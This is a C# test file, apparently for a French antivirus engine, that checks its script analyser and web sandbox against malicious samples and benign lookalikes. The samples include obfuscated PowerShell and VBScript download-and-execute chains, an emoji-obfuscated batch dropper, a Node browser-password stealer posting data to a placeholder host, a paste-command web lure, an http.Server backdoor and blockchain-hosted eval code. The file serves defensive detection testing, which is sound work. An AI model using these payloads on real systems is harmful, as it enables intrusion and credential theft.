        Calm("archive prise à une adresse en chiffres, seulement ouverte", Packed("https://203.0.113.90", opened, "Write-Host $msi.Name\r\n"), "donnees.ps1");
        Calm("archive du réseau local, installée en silence", Packed("https://192.168.1.20", opened, installs), "deploiement.ps1");
        Calm("archive d'un éditeur, installée en silence", Packed("https://essai.invalid", opened, installs), "installation.ps1");

        // Commande encodée : ce qu'elle cache est déplié aussi (labo du 18/12 : fichier .bat dont la commande n'était que notée).
        string encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes(picked));
        var line = CommandLineAnalyzer.Analyze(engine.Rules, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", S("powershell.exe -nop -", "enc ") + encoded, @"C:\Windows\System32\cmd.exe");
        truth($"Commande encodée aux mots piochés lettre par lettre ({line.Score})", line.Score >= o.MaliciousThreshold, "dépliée puis arrêtée");

        // 13. Défauts vus au labo le 18/12 : gros VBScript qui bâtit sa commande, batch aux noms en émojis, image qui devient
        // programme, adresses dans un texte encodé, code noyé sous des calculs inutiles.
        string parentheses = "Function Duis ([String]$Con){$Eff='';For($Orn=4;$Orn -lt $Con.Length-1;$Orn+=(4+1)){$Eff+=$Con.'Substring'($Orn,1)}$Eff}";
        string hiddenRun = parentheses + ";$a=Duis '" + Stride(S("(New-Object Net.Web", "Client).Download", "String('") + url + "a')") + "';.(Duis '" + Stride(S("i", "ex")) + "') $a";
        var grosVbs = new System.Text.StringBuilder("Afh = \"\"\r\n");
        for (int at = 0; at < hiddenRun.Length; at += 12)
        {
            grosVbs.Append("Afh = Afh + \"").Append(hiddenRun, at, Math.Min(12, hiddenRun.Length - at)).Append("\"\r\n");
            for (int k = 0; k < 220; k++)
            {
                grosVbs.Append("Afh = Afh + \"\"\r\nDim n").Append(at).Append('x').Append(k).Append("\r\n");
            }
        }

        grosVbs.Append(S("CreateObject(\"WScr", "ipt.Shell\").Run \"power", "shell.exe \" & Chr(34) & Afh & Chr(34), 0\r\n"));
        var lecture = System.Diagnostics.Stopwatch.StartNew();
        Caught($"gros VBScript qui bâtit sa commande morceau par morceau ({grosVbs.Length / 1024} Ko)", grosVbs.ToString(), "Commande.vbs");
        truth($"Cerveau scripts : gros VBScript lu sans s'éterniser ({lecture.ElapsedMilliseconds} ms)", lecture.Elapsed < TimeSpan.FromSeconds(30), "ni blocage, ni mémoire épuisée");
        truth("Déplieur : calcul écrit dans un pas de boucle", ScriptUnfolder.Arithmetic("(5+1)){") == 6 && ScriptUnfolder.Arithmetic("2*(3 - 1)") == 4 &&
            ScriptUnfolder.Arithmetic("$x") is null && ScriptUnfolder.Arithmetic("(5+") is null, "6, 4, rien, rien");

        string face = "\u250c( \u0ca0_\u0ca0)\u2518";
        string letters = S("power", "shell -w hid", "den -c \"(New-Object Net.Web", "Client).Download", "File('") + url + "a','C:\\Users\\Public\\a.exe');sta" + "rt C:\\Users\\Public\\a.exe\"";
        string pool = new string(letters.Where(char.IsLetter).Distinct().ToArray());
        string emoji = "@echo off\r\n%public:~4,1%%public:~5,1%t \"\u8272\u827e=" + pool + "\"\r\n" +
                       string.Concat(letters.Select(ch => pool.Contains(ch) ? $"%\u8272\u827e:~{pool.IndexOf(ch)},1%%{face}^{face}%" : ch.ToString())) + "\r\n";
        Caught("Batch aux noms de variables en émojis", emoji, "Koala.bat");
        Caught("image recopiée en programme puis lancée", "$t=$env:temp; cp Photos\\p1.jpg $t\\RuntimeBroker.exe; cp Photos\\p2.jpg $t\\umpdc.dll; start $t\\RuntimeBroker.exe\r\n", "Liste.ps1");
        string sites = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes("{\"u\":[\"https://www.essai-un.invalid/e\",\"https://www.essai-deux.invalid/e\",\"https://www.essai-trois.invalid/e\"]}"));
        // Jugé sans compter sur les règles publiques (absentes d'une machine de compilation neuve) : le cerveau seul donne 75,
        // donc mis de côté s'il vient d'Internet ; avec les règles livrées dans l'installateur, il est neutralisé partout.
        Doubted("adresses cachées dans un texte encodé", S("$c = [Text.Encoding]::UTF8.GetString([Convert]::From", "Base64String('") + sites + "')) | ConvertFrom-Json\r\nforeach ($u in $c.u) { $f = Join-Path $env:TEMP 'b.ps1'\r\n" +
            S("Invoke-Web", "Request -Uri $u -OutFile $f\r\n& power", "shell.exe -NoProfile -File $f }\r\n"), "Installe.ps1");
        var junk = Scan(string.Concat(Enumerable.Range(1, 60).Select(k => $"$v{k} = ([int]((((0x{k * 7919:X}L) + {k + 400}L + {k + 90}L) - {k + 90}L - {k + 400}L)))\r\n")), "Calcul.ps1");
        truth($"Cerveau scripts : code noyé sous des calculs inutiles ({junk.Score})", junk.Score >= 70 && junk.ThreatName == "Rempart:Script/Obfuscated.Junk", "alerte, et neutralisé s'il vient d'Internet");
        Calm("calcul de somme de contrôle", "function Get-Crc([byte[]]$b) { $r = 0xffffffffL\r\nforeach ($x in $b) { $r = ($r -shr 8) -bxor $t[($r -band 0xff) -bxor $x] }\r\n[void]$r\r\n1..8 | Out-Null\r\n$r -bxor 0xffffffffL }\r\n", "crc.ps1");
        Calm("copie d'images et d'un programme", "Copy-Item .\\images\\logo.png .\\dist\\logo.png\r\nCopy-Item notice.pdf dist\\notice.pdf; Copy-Item .\\src\\app.exe .\\dist\\app.exe\r\nStart-Process .\\dist\\app.exe\r\n", "publie.ps1");
        Calm("batch avec des pourcentages", "@echo off\r\nset \"NOM=Essai\"\r\necho Installation de %NOM% a 50% et bientot 100%\r\nfor %%f in (*.txt) do echo %%f %%~nf\r\ncopy \"%~dp0app.exe\" \"%ProgramFiles%\\%NOM%\\app.exe\"\r\necho %1 %2\r\n", "pose.bat");

        // Gestes ordinaires voisins : aucun avis.
        Calm("Batch qui télécharge et décompresse un outil dans son dossier",
            "@echo off\r\nsetlocal\r\ncd /d \"%~dp0\"\r\n" + S("cu", "rl -L -o tools.zip https://example.com/tools.zip\r\n") + "if errorlevel 1 exit /b 1\r\n" +
            S("ta", "r -xf tools.zip\r\n") + "tools\\gen.exe --all\r\n" + S("sta", "rt \"\" tools\\viewer.exe\r\n"), "prepare.cmd");
        Calm("installation PowerShell qui décompresse dans Temp",
            "$zip = Join-Path $env:TEMP 'outil.zip'\r\nInvoke-WebRequest -Uri 'https://example.com/outil.zip' -OutFile $zip\r\n" +
            "Expand-Archive -Path $zip -DestinationPath (Join-Path $env:TEMP 'outil') -Force\r\nStart-Process (Join-Path $env:TEMP 'outil\\setup.exe') -Wait\r\n",
            "installer-outil.ps1");
        Calm("PowerShell qui lit un texte hexadécimal par paires",
            "function ConvertFrom-Hex ($Text) { $bytes = @(); for ($i = 0; $i -lt $Text.Length; $i += 2) { $bytes += [Convert]::ToByte($Text.Substring($i, 2), 16) }; $bytes }\r\n" +
            "$b = ConvertFrom-Hex '48656c6c6f'\r\nWrite-Host ([Text.Encoding]::ASCII.GetString($b))\r\n", "hex.ps1");
        truth("Déplieur : vrai PowerShell reste PowerShell", ScriptUnfolder.Detect("param($Path)\r\nif (-not (Test-Path $Path)) { exit 1 }\r\nGet-ChildItem $Path | ForEach-Object { $_.Name }\r\nexit 0\r\n", ".ps1") == ScriptLanguage.PowerShell,
            "pas pris pour du Batch");

        // Service Windows Installer : jamais gelé (il sert toutes les installations) ; un msiexec client, ou lancé par un faux
        // services.exe, reste jugé comme les autres.
        string sys32 = Environment.GetFolderPath(Environment.SpecialFolder.System);
        var tracker = new Core.ProcessTracker(new TrustVerifier());
        tracker.OnStart(900_001, 4, Path.Combine(sys32, "services.exe"), DateTime.UtcNow);
        var msiService = tracker.OnStart(900_002, 900_001, Path.Combine(sys32, "msiexec.exe"), DateTime.UtcNow);
        msiService.CommandLine = Path.Combine(sys32, "msiexec.exe") + " /V";
        var msiClient = tracker.OnStart(900_003, 900_009, Path.Combine(sys32, "msiexec.exe"), DateTime.UtcNow);
        msiClient.CommandLine = "\"" + Path.Combine(sys32, "msiexec.exe") + "\" /i \"C:\\Users\\Public\\paquet.msi\" /V";
        tracker.OnStart(900_004, 900_009, Path.Combine(Path.GetTempPath(), "services.exe"), DateTime.UtcNow);
        var msiFake = tracker.OnStart(900_005, 900_004, Path.Combine(sys32, "msiexec.exe"), DateTime.UtcNow);
        msiFake.CommandLine = Path.Combine(sys32, "msiexec.exe") + " /qn";
        truth("Service Windows Installer : jamais mis en pause", tracker.IsInstallerService(msiService) && tracker.IsCritical(msiService), "protégé");
        truth("msiexec client (même avec /V à la fin) : jugé normalement", !tracker.IsInstallerService(msiClient) && !tracker.IsInstallerService(msiFake),
            "pas confondu avec le service");

        // Scripts sains ordinaires : aucun avis.
        Calm("VBScript d'administration ordinaire",
            "Option Explicit\r\nDim sh, fso, msg\r\nSet sh = CreateObject(\"WScript.Shell\")\r\nSet fso = CreateObject(\"Scripting.FileSystemObject\")\r\n" +
            "msg = \"Bonjour \" & sh.ExpandEnvironmentStrings(\"%USERNAME%\") & \", sauvegarde terminée.\"\r\n" +
            "Set re = New RegExp\r\nre.Pattern = \"\\d+\"\r\nSet m = re.Execute(msg)\r\nsh.Run \"notepad.exe C:\\rapport.txt\", 1, False\r\nWScript.Echo msg\r\n",
            "sauvegarde.vbs");
        Calm("bibliothèque JavaScript (Node)",
            "'use strict';\nconst path = require('path');\nmodule.exports = function (s) { return eval('(' + s + ')'); };\n" +
            "var b = \"" + Convert.ToBase64String(new byte[3000]) + "\";\n", "utils.js");
        var bundle = new StringBuilder("\"use strict\";\n");
        for (int i = 0; i < 60; i++)
        {
            bundle.Append("/***/ ").Append(i).Append(": ((module, exports, __webpack_require__) => { const m").Append(i)
                .Append(" = __webpack_require__(").Append(i + 100).Append("); module.exports = { run: (a) => \"wmic \" + \"process \" + a }; }),\n");
        }

        bundle.Append("const isPowerShell = shellPath.endsWith('pwsh.exe');\nconst vbs = 'Set sh = CreateObject(\"WScript.Shell\")';\n");
        Calm("extension d'éditeur (bundle Node qui cite WSH)", bundle.ToString(), "main.js");
        Calm("script Batch de compilation",
            "@echo off\r\nsetlocal\r\nset OUT=%~dp0build\r\nif not exist \"%OUT%\" mkdir \"%OUT%\"\r\necho Compilation ^& tests ^> %OUT%\\log.txt\r\n" +
            "\"%JAVA_HOME%\\bin\\javac\" -d \"%OUT%\" src\\*.java\r\nif errorlevel 1 goto :erreur\r\necho OK\r\ngoto :eof\r\n:erreur\r\necho Echec\r\n",
            "build.cmd");
        Calm("installation PowerShell ordinaire",
            "$ErrorActionPreference = 'Stop'\r\n$dest = Join-Path $env:TEMP 'setup.msi'\r\nWrite-Host (\"Téléchargement vers {0}\" -f $dest)\r\n" +
            "Invoke-WebRequest -Uri 'https://example.com/setup.msi' -OutFile $dest\r\nStart-Process msiexec.exe -ArgumentList '/i', $dest, '/qb' -Wait\r\n",
            "installer.ps1");
        Calm("script WSH qui écrit un rapport HTML",
            "var fso = new ActiveXObject(\"Scripting.FileSystemObject\");\nvar f = fso.CreateTextFile(\"rapport.html\", true);\n" +
            "for (var i = 0; i < 10; i++) { f.WriteLine(\"<tr><td>\" + i + \"</td><td>\" + (i * i) + \"</td></tr>\"); }\nf.Close();\n" +
            "new ActiveXObject(\"WScript.Shell\").Run(\"rapport.html\");\n", "rapport.js");
    }

    /// <summary>Scripts Node et pages web, exécutés dans le bac à sable (rien n'est réellement téléchargé, lu ni lancé).</summary>
    private static void WebTests(Action<string, bool, string> truth, string url)
    {
        ThreatFinding? Judge(string script, string name) =>
            ScriptBrain.Examine(script, Path.GetExtension(name), ScriptEmulator.Evidence(ScriptEmulator.Emulate(script, Path.GetExtension(name), name))).Finding;

        void Bad(string label, string script, string name, string threat, int atLeast)
        {
            var f = Judge(script, name);
            truth($"Bac à sable web : {label} ({f?.Score ?? 0})", f is not null && f.Score >= atLeast && f.Name == "Rempart:Script/" + threat, f?.Name ?? "aucun avis");
        }

        void Fine(string label, string script, string name)
        {
            var f = Judge(script, name);
            truth($"Bac à sable web : {label}", f is null, f?.Description ?? "aucun avis (faux positif évité)");
        }

        Bad("programme Node qui exécute le code reçu", S("const https = require('https');\nhttps.get('", url, "a', r => { let d = ''; r.on('data', c => d += c); r.on('end', () => { ev", "al(d); }); });\n"), "index.js", "RemoteCode", 85);
        Bad("module Node (import, await) qui exécute le code reçu", S("import axios from \"axios\";import{createRequire as c}from\"module\";const require=c(import.meta.url);const r=await axios.get(\"", url, "api\");new Func", "tion(\"require\",r.data.model)(require);\n"), "index.mjs", "RemoteCode", 85);
        Bad("programme Node qui lit les mots de passe du navigateur", "const fs = require('fs'), path = require('path'), axios = require('axios');\nconst base = path.join(process.env.LOCALAPPDATA, 'Google', 'Chrome', 'User Data');\n" +
            S("for (const p of fs.readdirSync(base)) { const f = path.join(base, p, 'Login", " Data'); if (fs.existsSync(f)) { const b = fs.readFileSync(f); axios.post('", url, "up', { n: p, d: b.toString('base64') }); } }\n"), "outil.js", "Stealer", 85);
        Bad("programme Node qui dépose et lance dans Temp", "import fs from 'node:fs'; import { spawn } from 'node:child_process'; import path from 'node:path'; import os from 'node:os';\n" +
            S("const p = path.join(os.tmpdir(), 'upd.exe'); const r = await fetch('", url, "u.bin'); fs.writeFileSync(p, Buffer.from(await r.arrayBuffer())); spa", "wn(p, [], { detached: true }).unref();\n"), "maj.mjs", "Downloader", 70);
        Bad("page web qui place une commande dans le presse-papiers", "document.addEventListener('DOMContentLoaded', function () { var b = document.getElementById('v'); b.addEventListener('click', function () {\n" +
            S(" var t = document.createElement('textarea'); t.value = 'power", "shell -w h -c \"iw", "r ", url, "x | ie", "x\"'; document.body.appendChild(t); t.select(); document.execCommand('copy'); }); });\n"), "verif.js", "PastedCommand", 85);

        // Serveur web détourné : une demande imaginaire lui est présentée dans le bac à sable.
        string hook = S("(nom, q, r) { if (q && q.method === 'POST') { let b = ''; q.on('data', x => b += x); q.on('end', () => { r.end(String(new Func", "tion(b)())); }); return true; } return avant.apply(this, arguments); };\n");
        Bad("serveur web détourné pour exécuter ce qu'on lui envoie", "const http = require('http'); const avant = http.Server.prototype.emit;\nhttp.Server.prototype.emit = function " + hook, "index.js", "ServerBackdoor", 85);
        Bad("le même, aux noms cachés", "const h = process.mainModule.require('ht' + 'tp'); const P = h.Server['proto' + 'type']; const c = ['em', 'it'].join(''); const avant = P[c];\nP[c] = function " + hook, "index.js", "RemoteCode", 85);
        Fine("mesure du temps de réponse d'un serveur", "const http = require('http'); const avant = http.Server.prototype.emit;\nhttp.Server.prototype.emit = function (nom, q, r) { if (nom === 'request') { const t = Date.now(); r.on('finish', () => console.log(q.method, Date.now() - t)); if (q.method === 'POST') { console.log('envoi'); } } return avant.apply(this, arguments); };\n", "mesure.js");
        Fine("serveur Node qui lit du JSON", "require('http').createServer((q, r) => { let b = ''; q.on('data', x => b += x); q.on('end', () => { try { r.end(JSON.stringify({ n: Object.keys(JSON.parse(b)).length })); } catch (e) { r.end('invalide'); } }); }).listen(3000);\n", "api.js");

        // Code rangé dans une chaîne de blocs : les adresses des nœuds sont brouillées dans le script.
        string Veiled(string t) => "[" + string.Join(",", t.Select(c => (c ^ 23).ToString(System.Globalization.CultureInfo.InvariantCulture))) + "].map(function(c){return String.fromCharCode(c^23)}).join(\"\")";
        Bad("code lu dans une chaîne de blocs", "var h=require('https');function q(m,p,f){var r=h.request({hostname:" + Veiled("eth.noeud-essai.invalid") + ",path:'/',method:'POST'},function(s){var d='';s.on('data',function(c){d+=c});s.on('end',function(){f(JSON.parse(d).result)})});" +
            S("r.write(JSON.stringify({jsonrpc:'2.0',method:m,params:p,id:1}));r.end()}q('eth_blockNumber',[],function(n){q('eth_getBlockByNumber',['0x'+parseInt(n,16).toString(16),true],function(b){ev", "al(Buffer.from(b.transactions[0].input.slice(2),'hex').toString('utf8'))})});"), "bloc.js", "EtherHiding", 85);
        Fine("portefeuille qui consulte un nœud public", "const https = require('https'); const r = https.request('https://eth.noeud-essai.invalid', { method: 'POST' }, s => { let d = ''; s.on('data', c => d += c); s.on('end', () => console.log(parseInt(JSON.parse(d).result, 16))); }); r.write(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_getBalance', params: ['0x" + new string('a', 40) + "', 'latest'] })); r.end();\n", "solde.js");

        Fine("serveur Node ordinaire", "const express = require('express'); const app = express(); const fs = require('fs'); app.get('/', (q, r) => r.send(fs.readFileSync('index.html', 'utf8'))); app.listen(3000);\n", "serveur.js");
        Fine("outil Node qui compile", "const { execSync } = require('child_process'); const fs = require('fs'); execSync('git rev-parse HEAD'); execSync('tsc -p .'); fs.writeFileSync('dist/version.json', '{}');\n", "build.js");
        Fine("outil Node qui télécharge des données", "const https = require('https'), fs = require('fs'); https.get('" + url + "data.json', r => { const f = fs.createWriteStream('data.json'); r.pipe(f); f.on('finish', () => console.log('ok')); });\n", "donnees.js");
        Fine("page web ordinaire", "(function () { window.addEventListener('load', function () { var n = document.querySelector('.menu'); n.addEventListener('click', function () { n.classList.toggle('open'); navigator.clipboard.writeText('" + url + "partage'); }); fetch('/api').then(function (r) { return r.json(); }).then(function (j) { n.textContent = j.name; }); }); })();\n", "menu.js");
        Fine("bibliothèque universelle", "(function (root, factory) { if (typeof define === 'function' && define.amd) { define([], factory); } else if (typeof module === 'object' && module.exports) { module.exports = factory(); } else { root.Lib = factory(); } }(this, function () { return { add: function (a, b) { return a + b; } }; }));\n", "lib.js");
    }
}
